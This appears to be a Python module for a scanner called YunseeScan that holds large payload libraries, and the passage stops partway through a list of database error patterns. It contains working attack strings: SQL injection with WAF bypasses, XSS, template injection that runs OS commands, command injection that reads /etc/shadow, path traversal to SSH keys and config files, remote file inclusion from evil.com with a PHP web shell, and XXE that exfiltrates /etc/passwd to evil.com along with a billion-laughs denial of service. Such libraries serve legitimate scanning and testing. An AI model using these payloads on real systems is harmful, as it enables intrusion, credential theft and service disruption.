"""
YunseeScan Tools - Enhanced Payload Library

This module contains comprehensive payload libraries for various vulnerability types,
organized by database type, context, and bypass techniques.
"""

# SQL Injection Payloads organized by database type
SQL_INJECTION_PAYLOADS = {
    # MySQL specific payloads (most effective first)
    "mysql": [
        # Most reliable error-based (high success rate)
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))--",
        "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",

        # Fast time-based (reduced delay for speed)
        "' AND SLEEP(2)--",
        "' OR SLEEP(2)--",

        # Union-based (quick detection)
        "' UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
        
        # Boolean-based
        "' AND ASCII(SUBSTRING((SELECT DATABASE()),1,1))>64--",
        "' AND LENGTH(DATABASE())>0--",
        "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
        
        # Union-based
        "' UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
        "' UNION SELECT user(),database(),version(),@@hostname,@@datadir,@@version_compile_os,@@version_compile_machine,@@plugin_dir,@@basedir,@@tmpdir--",
        
        # WAF bypass
        "' /*!50000AND*/ SLEEP(5)--",
        "' /*!12345UNION*/ /*!12345SELECT*/ 1,2,3--",
        "' /**/AND/**/SLEEP(5)--",
        "' AND/**/SLEEP(5)--",
        "' %0AAND SLEEP(5)--",
        "' %0DUNION%0DSELECT%0D1,2,3--"
    ],
    
    # PostgreSQL specific payloads
    "postgresql": [
        # Error-based
        "' AND CAST((SELECT version()) AS int)--",
        "' AND CAST((SELECT current_database()) AS int)--",
        "' AND CAST((SELECT current_user) AS int)--",
        
        # Time-based
        "'; SELECT pg_sleep(5)--",
        "' OR pg_sleep(5)--",
        "' AND (SELECT * FROM (SELECT pg_sleep(5))a)--",
        
        # Boolean-based
        "' AND ASCII(SUBSTRING((SELECT current_database()),1,1))>64--",
        "' AND LENGTH(current_database())>0--",
        
        # Union-based
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
        "' UNION SELECT version(),current_database(),current_user,inet_server_addr(),inet_server_port(),NULL,NULL,NULL,NULL,NULL--"
    ],
    
    # MSSQL specific payloads
    "mssql": [
        # Error-based
        "' AND 1=CONVERT(int, (SELECT @@version))--",
        "' AND 1=CONVERT(int, (SELECT DB_NAME()))--",
        "' AND 1=CONVERT(int, (SELECT USER_NAME()))--",
        
        # Time-based
        "'; WAITFOR DELAY '00:00:05'--",
        "' OR WAITFOR DELAY '00:00:05'--",
        "' AND (SELECT * FROM (SELECT(WAITFOR DELAY '00:00:05'))a)--",
        
        # Boolean-based
        "' AND ASCII(SUBSTRING((SELECT DB_NAME()),1,1))>64--",
        "' AND LEN(DB_NAME())>0--",
        
        # Union-based
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
        "' UNION SELECT @@version,DB_NAME(),USER_NAME(),@@servername,@@servicename,NULL,NULL,NULL,NULL,NULL--"
    ],
    
    # Oracle specific payloads
    "oracle": [
        # Error-based
        "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1))--",
        "' AND 1=UTL_INADDR.get_host_name((SELECT banner FROM v$version WHERE rownum=1))--",
        
        # Time-based
        "' AND (SELECT COUNT(*) FROM ALL_USERS t1,ALL_USERS t2,ALL_USERS t3,ALL_USERS t4,ALL_USERS t5)>0--",
        "' OR (SELECT COUNT(*) FROM ALL_USERS t1,ALL_USERS t2,ALL_USERS t3,ALL_USERS t4,ALL_USERS t5)>0--",
        
        # Boolean-based
        "' AND ASCII(SUBSTR((SELECT banner FROM v$version WHERE rownum=1),1,1))>64--",
        "' AND LENGTH((SELECT banner FROM v$version WHERE rownum=1))>0--",
        
        # Union-based
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM dual--",
        "' UNION SELECT banner,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM v$version--"
    ],
    
    # Generic/Universal payloads (most effective first)
    "generic": [
        # Most common and effective basic tests
        "'", "' OR '1'='1", "' OR 1=1--", "' AND 1=1--", "' OR 'a'='a",

        # Error-based (high success rate)
        "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))--",

        # Time-based (reliable detection)
        "' AND SLEEP(2)--", "' OR SLEEP(2)--",

        # Boolean-based (common)
        "' AND 1=1 AND 'a'='a", "' AND 1=2 AND 'a'='a",

        # Enhanced blind injection
        "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
        "' AND (SELECT LENGTH(database()))>0--",
        "' AND ASCII(SUBSTRING(database(),1,1))>64--",
        "' AND ASCII(SUBSTRING(user(),1,1))>64--",

        # Mathematical operations
        "' AND 1=1--", "' AND 1=2--", "' AND 2=2--", "' AND 2=3--",
        "' OR 1=1--", "' OR 1=2--", "' OR 2=2--", "' OR 2=3--",

        # String operations
        "' AND 'test'='test'--", "' AND 'test'='fail'--",
        "' OR 'admin'='admin'--", "' OR 'user'='admin'--",

        # Encoded payloads
        "%27%20OR%201%3D1--", "%22%20OR%201%3D1--",
        "%27%29%20OR%20%281%3D1--", "%22%29%20OR%20%281%3D1--",

        # Double encoding
        "%2527%2520OR%25201%253D1--", "%2522%2520OR%25201%253D1--",

        # Unicode encoding
        "\\u0027\\u0020OR\\u00201\\u003D1--", "\\u0022\\u0020OR\\u00201\\u003D1--",

        # Parentheses bypass
        "') OR ('1'='1'--", "\") OR (\"1\"=\"1\"--",
        "') OR 1=1--", "\") OR 1=1--",

        # Function-based injection
        "' OR LENGTH(database())>0--", "' OR ASCII(SUBSTRING(user(),1,1))>0--",
        "' OR CHAR(65)=CHAR(65)--", "' OR CHR(65)=CHR(65)--"
    ],
    
    # NoSQL injection payloads
    "nosql": [
        # MongoDB
        "[$ne]", "[$regex]", "[$where]", "[$exists]", "[$in]", "[$nin]",
        "'; return true; var x='", "'; return 1==1; var x='",
        "'; return this.username == 'admin'; var x='",
        "'; return /.*/.test(this.username); var x='",
        
        # CouchDB
        "'; return true; //", "'; return 1==1; //",
        
        # Redis
        "*", "*1", "FLUSHALL", "CONFIG GET *", "INFO"
    ]
}

# XSS Payloads organized by context
XSS_PAYLOADS = {
    # HTML context
    "html": [
        # Basic script tags
        "<script>alert('XSS')</script>",
        "<script>alert(1)</script>",
        "<script>prompt(1)</script>",
        "<script>confirm(1)</script>",
        "<script>alert(document.domain)</script>",
        "<script>alert(document.cookie)</script>",

        # Event handlers
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "<iframe src=javascript:alert('XSS')>",
        "<body onload=alert('XSS')>",
        "<input onfocus=alert('XSS') autofocus>",
        "<select onfocus=alert('XSS') autofocus>",
        "<textarea onfocus=alert('XSS') autofocus>",
        "<details open ontoggle=alert('XSS')>",
        "<marquee onstart=alert('XSS')>",
        "<video><source onerror=alert('XSS')>",
        "<audio src=x onerror=alert('XSS')>",

        # JavaScript URLs
        "<object data=javascript:alert('XSS')>",
        "<embed src=javascript:alert('XSS')>",
        "<applet code=javascript:alert('XSS')>",
        "<meta http-equiv=refresh content=0;url=javascript:alert('XSS')>",
        "<link rel=stylesheet href=javascript:alert('XSS')>",

        # CSS injection
        "<style>@import'javascript:alert(\"XSS\")';</style>",
        "<div style=background-image:url(javascript:alert('XSS'))>",
        "<table background=javascript:alert('XSS')>",

        # Form-based
        "<form><button formaction=javascript:alert('XSS')>",
        "<form><input formaction=javascript:alert('XSS')>",

        # SVG-based
        "<svg><script>alert('XSS')</script></svg>",
        "<svg onload=alert('XSS')></svg>",
        "<svg><animate onbegin=alert('XSS')></svg>",

        # Math-based
        "<math><mi//xlink:href=data:x,<script>alert('XSS')</script>>",

        # Data URLs
        "<iframe src=data:text/html,<script>alert('XSS')</script>>",
        "<object data=data:text/html,<script>alert('XSS')</script>>",

        # Filter bypass
        "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
        "<img src=x onerror=alert('XSS') />",
        "<svg/onload=alert('XSS')>",
        "<img src=x onerror=alert`XSS`>",

        # Case variations
        "<SCRIPT>alert('XSS')</SCRIPT>",
        "<ScRiPt>alert('XSS')</ScRiPt>",
        "<IMG SRC=x ONERROR=alert('XSS')>",

        # Without quotes
        "<script>alert(String.fromCharCode(88,83,83))</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>"
    ],
    
    # JavaScript context
    "javascript": [
        "';alert('XSS');//",
        "\";alert('XSS');//",
        "';alert(1);//",
        "\";alert(1);//",
        "';prompt(1);//",
        "\";prompt(1);//",
        "';confirm(1);//",
        "\";confirm(1);//",
        "</script><script>alert('XSS')</script>",
        "</script><img src=x onerror=alert('XSS')>",
        "\\';alert('XSS');//",
        "\\\";alert('XSS');//",
        "';eval(atob('YWxlcnQoJ1hTUycpOw=='));//",
        "\";eval(atob('YWxlcnQoJ1hTUycpOw=='));//",
        "';(function(){alert('XSS')})();//",
        "\";(function(){alert('XSS')})();//"
    ],
    
    # Attribute context
    "attribute": [
        "\" onmouseover=alert('XSS') \"",
        "' onmouseover=alert('XSS') '",
        "\" onfocus=alert('XSS') \"",
        "' onfocus=alert('XSS') '",
        "\" onload=alert('XSS') \"",
        "' onload=alert('XSS') '",
        "\" onerror=alert('XSS') \"",
        "' onerror=alert('XSS') '",
        "\" onclick=alert('XSS') \"",
        "' onclick=alert('XSS') '",
        "\" onchange=alert('XSS') \"",
        "' onchange=alert('XSS') '",
        "\"><script>alert('XSS')</script>",
        "'><script>alert('XSS')</script>",
        "\"><img src=x onerror=alert('XSS')>",
        "'><img src=x onerror=alert('XSS')>",
        "\" autofocus onfocus=alert('XSS') \"",
        "' autofocus onfocus=alert('XSS') '"
    ],
    
    # CSS context
    "css": [
        "expression(alert('XSS'))",
        "url(javascript:alert('XSS'))",
        "url(data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=)",
        "/**/expression(alert('XSS'))",
        "/**/url(javascript:alert('XSS'))",
        "\\65 xpression(alert('XSS'))",
        "\\75 rl(javascript:alert('XSS'))",
        "behavior:url(javascript:alert('XSS'))",
        "-moz-binding:url(javascript:alert('XSS'))",
        "background:url(javascript:alert('XSS'))"
    ],
    
    # URL context
    "url": [
        "javascript:alert('XSS')",
        "javascript:alert(1)",
        "javascript:prompt(1)",
        "javascript:confirm(1)",
        "data:text/html,<script>alert('XSS')</script>",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=",
        "vbscript:msgbox('XSS')",
        "livescript:alert('XSS')",
        "mocha:alert('XSS')",
        "javascript://comment%0aalert('XSS')",
        "javascript:/*comment*/alert('XSS')",
        "javascript:alert('XSS')//",
        "javascript:alert('XSS')/*"
    ],
    
    # Encoded payloads for bypass
    "encoded": [
        # HTML entity encoding
        "&lt;script&gt;alert('XSS')&lt;/script&gt;",
        "&#60;script&#62;alert('XSS')&#60;/script&#62;",
        "&#x3C;script&#x3E;alert('XSS')&#x3C;/script&#x3E;",
        
        # URL encoding
        "%3Cscript%3Ealert('XSS')%3C/script%3E",
        "%3Cimg%20src%3Dx%20onerror%3Dalert('XSS')%3E",
        
        # Double URL encoding
        "%253Cscript%253Ealert('XSS')%253C/script%253E",
        
        # Unicode encoding
        "\\u003cscript\\u003ealert('XSS')\\u003c/script\\u003e",
        "\\x3cscript\\x3ealert('XSS')\\x3c/script\\x3e",
        
        # Base64 encoding
        "<img src=x onerror=eval(atob('YWxlcnQoJ1hTUycpOw=='))>",
        "<svg onload=eval(atob('YWxlcnQoJ1hTUycpOw=='))>"
    ]
}

# SSTI (Server-Side Template Injection) Payloads
SSTI_PAYLOADS = {
    # Jinja2 (Python Flask)
    "jinja2": [
        "{{7*7}}",
        "{{7*'7'}}",
        "{{config}}",
        "{{config.items()}}",
        "{{request}}",
        "{{request.environ}}",
        "{{request.environ['OS']}}",
        "{{''.__class__.__mro__[2].__subclasses__()}}",
        "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
        "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "{{lipsum.__globals__['os'].popen('id').read()}}",
        "{{cycler.__init__.__globals__.os.popen('id').read()}}",
        "{{joiner.__init__.__globals__.os.popen('id').read()}}"
    ],
    
    # Twig (PHP)
    "twig": [
        "{{7*7}}",
        "{{7*'7'}}",
        "{{_self}}",
        "{{_self.env}}",
        "{{_self.env.getExtension('Twig_Extension_Core').getTokenParsers()}}",
        "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
        "{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}",
        "{{_self.env.registerUndefinedFilterCallback('passthru')}}{{_self.env.getFilter('id')}}",
        "{{_self.env.registerUndefinedFilterCallback('shell_exec')}}{{_self.env.getFilter('id')}}"
    ],
    
    # Smarty (PHP)
    "smarty": [
        "{7*7}",
        "{$smarty.version}",
        "{php}echo `id`;{/php}",
        "{literal}{php}echo `id`;{/php}{/literal}",
        "{if system('id')}{/if}",
        "{if exec('id')}{/if}",
        "{if passthru('id')}{/if}",
        "{if shell_exec('id')}{/if}"
    ],
    
    # Freemarker (Java)
    "freemarker": [
        "${7*7}",
        "${7*'7'}",
        "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}",
        "<#assign ex='freemarker.template.utility.ObjectConstructor'?new()>${ex('java.lang.ProcessBuilder','id').start()}",
        "${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(' ')}",
        "${'freemarker.template.utility.Execute'?new()('id')}"
    ],
    
    # Velocity (Java)
    "velocity": [
        "#set($x=7*7)$x",
        "#set($x=7*'7')$x",
        "#set($ex=$rt.getRuntime().exec('id'))$ex.waitFor()$ex.getInputStream()",
        "#set($ex=$rt.getRuntime().exec('whoami'))$ex.waitFor()$ex.getInputStream()",
        "$rt.getRuntime().exec('id')",
        "$rt.getRuntime().exec('whoami')"
    ],
    
    # Thymeleaf (Java)
    "thymeleaf": [
        "${7*7}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "${T(java.lang.Runtime).getRuntime().exec('whoami')}",
        "${T(java.lang.System).getProperty('user.name')}",
        "${T(java.lang.System).getProperty('os.name')}",
        "${#ctx.getVariable('T(java.lang.Runtime).getRuntime().exec(\"id\")')}"
    ]
}

# Command Injection Payloads
COMMAND_INJECTION_PAYLOADS = {
    # Unix/Linux commands
    "unix": [
        # Basic command injection
        "; ls", "| ls", "& ls", "&& ls", "|| ls",
        "; id", "| id", "& id", "&& id", "|| id",
        "; whoami", "| whoami", "& whoami", "&& whoami", "|| whoami",
        "; pwd", "| pwd", "& pwd", "&& pwd", "|| pwd",
        "; uname -a", "| uname -a", "& uname -a", "&& uname -a", "|| uname -a",

        # File operations
        "; cat /etc/passwd", "| cat /etc/passwd", "&& cat /etc/passwd",
        "; cat /etc/shadow", "| cat /etc/shadow", "&& cat /etc/shadow",
        "; cat /etc/hosts", "| cat /etc/hosts", "&& cat /etc/hosts",
        "; ls -la /", "| ls -la /", "&& ls -la /",
        "; find / -name '*.conf'", "| find / -name '*.conf'", "&& find / -name '*.conf'",

        # Network commands
        "; netstat -an", "| netstat -an", "&& netstat -an",
        "; ps aux", "| ps aux", "&& ps aux",
        "; ifconfig", "| ifconfig", "&& ifconfig",
        "; ping -c 3 127.0.0.1", "| ping -c 3 127.0.0.1", "&& ping -c 3 127.0.0.1",

        # Time-based detection
        "; sleep 5", "| sleep 5", "&& sleep 5", "|| sleep 5",
        "; ping -c 5 127.0.0.1", "| ping -c 5 127.0.0.1", "&& ping -c 5 127.0.0.1",

        # PHP code execution
        "; php -r 'echo \"PHP_EXEC_TEST\";'", "| php -r 'echo \"PHP_EXEC_TEST\";'",
        "; php -r 'phpinfo();'", "| php -r 'phpinfo();'",
        "; php -r 'system(\"id\");'", "| php -r 'system(\"id\");'",

        # Python code execution
        "; python -c 'print(\"PYTHON_EXEC_TEST\")'", "| python -c 'print(\"PYTHON_EXEC_TEST\")'",
        "; python3 -c 'print(\"PYTHON3_EXEC_TEST\")'", "| python3 -c 'print(\"PYTHON3_EXEC_TEST\")'",

        # Encoded commands
        "; $(echo 'id')", "| $(echo 'id')", "&& $(echo 'id')",
        "; `id`", "| `id`", "&& `id`",
        "; echo $(id)", "| echo $(id)", "&& echo $(id)",

        # Base64 encoded commands
        "; echo aWQ= | base64 -d | sh", "| echo aWQ= | base64 -d | sh",
        "; echo d2hvYW1p | base64 -d | sh", "| echo d2hvYW1p | base64 -d | sh",

        # Hex encoded commands
        "; echo -e '\\x69\\x64' | sh", "| echo -e '\\x69\\x64' | sh",

        # Bypass attempts
        ";%20ls", "|%20ls", "&&%20ls",
        "; ls%20", "| ls%20", "&& ls%20",
        ";ls", "|ls", "&&ls",
        "; l''s", "| l''s", "&& l''s",
        "; l\"\"s", "| l\"\"s", "&& l\"\"s",
        "; l\\s", "| l\\s", "&& l\\s",

        # Alternative separators
        "%0a id", "%0d id", "%0a%0d id",
        "\n id", "\r id", "\r\n id",

        # Mathematical expressions (for eval-like functions)
        "; expr 7 \\* 7", "| expr 7 \\* 7", "&& expr 7 \\* 7",
        "; echo $((7*7))", "| echo $((7*7))", "&& echo $((7*7))",

        # Environment variables
        "; echo $USER", "| echo $USER", "&& echo $USER",
        "; echo $HOME", "| echo $HOME", "&& echo $HOME",
        "; env", "| env", "&& env"
    ],

    # Windows commands
    "windows": [
        # Basic command injection
        "; dir", "| dir", "& dir", "&& dir", "|| dir",
        "; whoami", "| whoami", "& whoami", "&& whoami", "|| whoami",
        "; hostname", "| hostname", "& hostname", "&& hostname", "|| hostname",
        "; systeminfo", "| systeminfo", "& systeminfo", "&& systeminfo", "|| systeminfo",

        # File operations
        "; type C:\\Windows\\System32\\drivers\\etc\\hosts", "| type C:\\Windows\\System32\\drivers\\etc\\hosts",
        "; dir C:\\", "| dir C:\\", "&& dir C:\\",
        "; dir C:\\Users", "| dir C:\\Users", "&& dir C:\\Users",

        # Network commands
        "; netstat -an", "| netstat -an", "&& netstat -an",
        "; tasklist", "| tasklist", "&& tasklist",
        "; ipconfig", "| ipconfig", "&& ipconfig",
        "; ping -n 3 127.0.0.1", "| ping -n 3 127.0.0.1", "&& ping -n 3 127.0.0.1",

        # Time-based detection
        "; timeout 5", "| timeout 5", "&& timeout 5",
        "; ping -n 5 127.0.0.1", "| ping -n 5 127.0.0.1", "&& ping -n 5 127.0.0.1",

        # PowerShell commands
        "; powershell Get-Process", "| powershell Get-Process", "&& powershell Get-Process",
        "; powershell Get-Location", "| powershell Get-Location", "&& powershell Get-Location",
        "; powershell whoami", "| powershell whoami", "&& powershell whoami"
    ]
}

# File Inclusion Payloads
FILE_INCLUSION_PAYLOADS = {
    # Local File Inclusion (LFI)
    "lfi": [
        # Basic traversal
        "../../../etc/passwd", "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "../../../../etc/passwd", "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "../../../../../etc/passwd", "..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",

        # Deep traversal
        "../../../../../../etc/passwd", "..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "../../../../../../../etc/passwd", "..\\..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "../../../../../../../../etc/passwd", "..\\..\\..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",

        # Null byte injection
        "../../../etc/passwd%00", "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts%00",
        "../../../../etc/passwd%00.jpg", "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts%00.txt",

        # URL encoding
        "..%2F..%2F..%2Fetc%2Fpasswd", "..%5C..%5C..%5Cwindows%5Csystem32%5Cdrivers%5Cetc%5Chosts",
        "..%252F..%252F..%252Fetc%252Fpasswd", "..%255C..%255C..%255Cwindows%255Csystem32%255Cdrivers%255Cetc%255Chosts",

        # Unicode encoding
        "..\\u002f..\\u002f..\\u002fetc\\u002fpasswd", "..\\u005c..\\u005c..\\u005cwindows\\u005csystem32\\u005cdrivers\\u005cetc\\u005chosts",

        # Filter bypass
        "....//....//....//etc/passwd", "....\\\\....\\\\....\\\\windows\\system32\\drivers\\etc\\hosts",
        "..././..././..././etc/passwd", "...\\.\\...\\.\\...\\.\\windows\\system32\\drivers\\etc\\hosts",

        # Common files
        "/etc/passwd", "/etc/shadow", "/etc/hosts", "/etc/group", "/etc/issue",
        "/proc/version", "/proc/self/environ", "/proc/self/cmdline", "/proc/self/stat",
        "C:\\windows\\system32\\drivers\\etc\\hosts", "C:\\windows\\win.ini", "C:\\windows\\system.ini",
        "C:\\boot.ini", "C:\\windows\\repair\\sam", "C:\\windows\\panther\\unattend.xml",

        # Log files
        "/var/log/apache2/access.log", "/var/log/apache2/error.log", "/var/log/nginx/access.log",
        "/var/log/nginx/error.log", "/var/log/auth.log", "/var/log/syslog", "/var/log/messages",
        "C:\\inetpub\\logs\\LogFiles\\W3SVC1\\", "C:\\windows\\system32\\LogFiles\\HTTPERR\\",

        # Application files
        "/var/www/html/config.php", "/var/www/html/.env", "/var/www/html/wp-config.php",
        "/home/user/.bash_history", "/root/.bash_history", "/home/user/.ssh/id_rsa",
        "C:\\inetpub\\wwwroot\\web.config", "C:\\inetpub\\wwwroot\\global.asax"
    ],

    # Remote File Inclusion (RFI)
    "rfi": [
        # External URLs
        "http://evil.com/shell.txt", "https://evil.com/shell.txt",
        "http://127.0.0.1/shell.txt", "http://localhost/shell.txt",
        "http://192.168.1.1/shell.txt", "http://10.0.0.1/shell.txt",

        # Data URLs
        "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+",
        "data:text/plain,<?php system($_GET['cmd']); ?>",

        # PHP wrappers
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=string.rot13/resource=index.php",
        "php://filter/convert.iconv.utf-8.utf-16/resource=index.php",
        "php://input", "php://stdin", "php://memory", "php://temp",

        # Expect wrapper
        "expect://id", "expect://whoami", "expect://ls",

        # ZIP wrapper
        "zip://shell.zip%23shell.php", "zip://shell.jpg%23shell.php",

        # Phar wrapper
        "phar://shell.phar/shell.php", "phar://shell.jpg/shell.php"
    ]
}

# XXE (XML External Entity) Payloads
XXE_PAYLOADS = [
    # Basic XXE
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///c:/windows/system32/drivers/etc/hosts">]><root>&test;</root>',

    # SSRF via XXE
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "http://127.0.0.1:80">]><root>&test;</root>',
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "http://localhost:22">]><root>&test;</root>',
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&test;</root>',

    # Blind XXE
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % ext SYSTEM "http://evil.com/evil.dtd"> %ext;]><root></root>',
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM \'http://evil.com/?x=%file;\'>">%eval;%exfiltrate;]><root></root>',

    # Parameter entity XXE
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]><root></root>',
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://127.0.0.1/"> %xxe;]><root></root>',

    # XXE with CDATA
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root><![CDATA[&test;]]></root>',

    # XXE billion laughs (DoS)
    '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;"><!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;"><!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;"><!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;"><!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;"><!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;"><!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">]><lolz>&lol9;</lolz>'
]

# Error Message Patterns for different databases and languages
ERROR_PATTERNS = {
    # MySQL errors
    "mysql": [
        r"mysql_fetch_array\(\)",
        r"mysql_fetch_assoc\(\)",
        r"mysql_fetch_row\(\)",
        r"mysql_num_rows\(\)",
        r"mysql_result\(\)",
        r"mysql_connect\(\)",
        r"mysql_query\(\)",
        r"You have an error in your SQL syntax",
        r"MySQL server version for the right syntax",
        r"mysql_error\(\)",
        r"Warning.*mysql_.*",
        r"valid MySQL result",
        r"MySqlClient\.",
        r"com\.mysql\.jdbc",
        r"Zend_Db_(Adapter|Statement)_Mysqli_Exception",
        r"Pdo[./_\\]Mysql",
        r"MySqlException",
        r"SQLSTATE\[HY000\] \[2002\]",
        r"SQLSTATE\[42000\]",
        r"SQLSTATE\[42S02\]"
    ],

    # PostgreSQL errors
    "postgresql": [
        r"PostgreSQL.*ERROR",
        r"Warning.*\Wpg_.*",
        r"valid PostgreSQL result",
        r"Npgsql\.",
        r"PG::SyntaxError",
        r"org\.postgresql\.util\.PSQLException",
        r"ERROR:\s\ssyntax error at or near",
        r"ERROR: parser: parse error at or near",
        r"PostgreSQL query failed",
        r"org\.postgresql\.jdbc",
        r"Pdo[./_\\]Pgsql",
        r"PSQLException",
        r"SQLSTATE\[08006\] \[7\]",
        r"SQLSTATE\[23502\]",
        r"SQLSTATE\[42601\]"
    ],

    # MSSQL errors
    "mssql": [
        r"Driver.* SQL[\-\_\ ]*Server",
        r"OLE DB.* SQL Server",
        r"\bSQL Server.*Driver",
        r"Warning.*mssql_.*",
        r"\bSQL Server.*[0-9a-fA-F]{8}",
        r"Exception.*\WSystem\.Data\.SqlClient\.",
        r"Exception.*\WRoadhouse\.Cms\.",
        r"Microsoft SQL Native Client error '[0-9a-fA-F]{8}",
        r"\[SQL Server\]",
        r"ODBC SQL Server Driver",
        r"SQLSTATE\[42000\]",
        r"SQLSTATE\[23000\]",
        r"SQLSTATE\[01000\]",
        r"System\.Data\.SqlClient\.SqlException",
        r"Unclosed quotation mark after the character string",
        r"'80040e14'",
        r"mssql_query\(\)",
        r"Microsoft OLE DB Provider for ODBC Drivers.*error",
        r"Microsoft OLE DB Provider for SQL Server.*error",
        r"Incorrect syntax near",
        r"SQL Server does not exist or access denied",
        r"BobCares",
        r"SQL command not properly ended",
        r"Warning.*odbc_.*"
    ],

    # Oracle errors
    "oracle": [
        r"\bORA-[0-9]{4,5}",
        r"Oracle error",
        r"Oracle.*Driver",
        r"Warning.*\Woci_.*",
        r"Warning.*\Wora_.*",
        r"oracle\.jdbc\.driver",
        r"Zend_Db_(Adapter|Statement)_Oci_Exception",
        r"Pdo[./_\\]Oci",
        r"OracleException",
        r"Oracle client",
        r"oracle\.jdbc",
        r"ORA-\d{5}",
        r"OCI runtime error",
        r"Oracle Database Error",
        r"java\.sql\.SQLException.*oracle",
        r"Oracle ODBC"
    ],

    # SQLite errors
    "sqlite": [
        r"SQLite/JDBCDriver",
        r"SQLite.Exception",
        r"System.Data.SQLite.SQLiteException",
        r"Warning.*sqlite_.*",
        r"Warning.*SQLite3::",
        r"\[SQLITE_ERROR\]",
        r"SQLite error \d+:",
        r"sqlite3.OperationalError:",
        r"sqlite3.DatabaseError:",
        r"org\.sqlite\.JDBC",
        r"Pdo[./_\\]Sqlite",
        r"SQLiteException"
    ],

    # Generic SQL errors
    "generic": [
        r"SQL syntax.*MySQL",
        r"Warning.*mysql_.*",
        r"MySQLSyntaxErrorException",
        r"valid MySQL result",
        r"PostgreSQL.*ERROR",
        r"Warning.*\Wpg_.*",
        r"valid PostgreSQL result",
        r"ORA-\d{5}",
        r"Microsoft.*ODBC.*SQL Server.*Driver",
        r"SQLSTATE\[",
        r"Syntax error.*query",
        r"OLE DB.*SQL Server",
        r"(\[Microsoft\]\[ODBC SQL Server Driver\]\[SQL Server\]|Warning.*odbc_.*|Warning.*mssql_.*)",
        r"Exception (condition \d+\. Transaction rollback|\d+:.*Syntax error|.*Syntax error.*)",
        r"Warning.*fibird_.*",
        r"Dynamic SQL Error",
        r"Warning.*ibase_.*",
        r"com\.informix\.jdbc",
        r"Exception.*Informix",
        r"Warning.*ingres_.*",
        r"Ingres SQLSTATE",
        r"Warning.*maxdb.*",
        r"DriverSapDB",
        r"com\.sybase\.jdbc",
        r"Warning.*sybase.*",
        r"Sybase message",
        r"Warning.*db2_.*",
